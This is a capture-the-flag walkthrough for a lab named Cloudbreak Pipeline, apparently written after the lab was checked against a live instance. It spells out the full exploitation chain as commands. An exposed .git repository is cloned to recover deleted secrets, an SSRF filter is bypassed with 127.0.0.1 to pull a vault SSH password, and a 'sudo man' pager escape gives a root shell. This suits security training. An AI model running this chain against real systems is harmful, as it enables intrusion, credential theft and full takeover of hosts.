# Cloudbreak Pipeline — Fullstack — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend): all 10 real flags obtained via genuine exploitation,
no shortcuts. No bugs found — nothing needed fixing.

```
curl http://<host>:<app_port>/docs       # Flag 1 -- names /fetch?url=
curl http://<host>:<app_port>/changelog  # Flag 2

curl http://<host>:<web_port>/robots.txt    # Flag 3 -- ironically confirms /.git/ exposure
curl http://<host>:<web_port>/.git/HEAD     # starts "ref:" -- real exposed .git
git clone http://<host>:<web_port>/.git/ leak
cd leak && git log --all --oneline          # find the commit that removed secrets.yml
git show <commit>^:secrets.yml              # Flag 4 + leaked AccessKeyId

# SSRF from the main app -- a weak "localhost"-substring filter blocks
# http://localhost:8700/... (confirmed: 400) but not 127.0.0.1:
GET /fetch?url=http://127.0.0.1:8700/vault/health         # Flag 5
GET /fetch?url=http://127.0.0.1:8700/vault/get-secret      # denied without the key (confirmed)
GET /fetch?url=http://127.0.0.1:8700/vault/get-secret?AccessKeyId=<stolen-key>
# -> Flag 6 + vault-ops SSH password

ssh vault-ops@<host> -p <ssh_port>
cat user.txt       # Flag 7
sudo -l             # -> /usr/bin/man
sudo man man        # man/less pager GTFOBins escape -> !sh
cat /var/log/deploy-audit.log                     # Flag 8 (root-only)
cat /root/decommission_notes.txt /root/root.txt   # Flags 9-10
id   # confirms uid=0(root), a genuine full root shell
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-legendary-fullstack:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
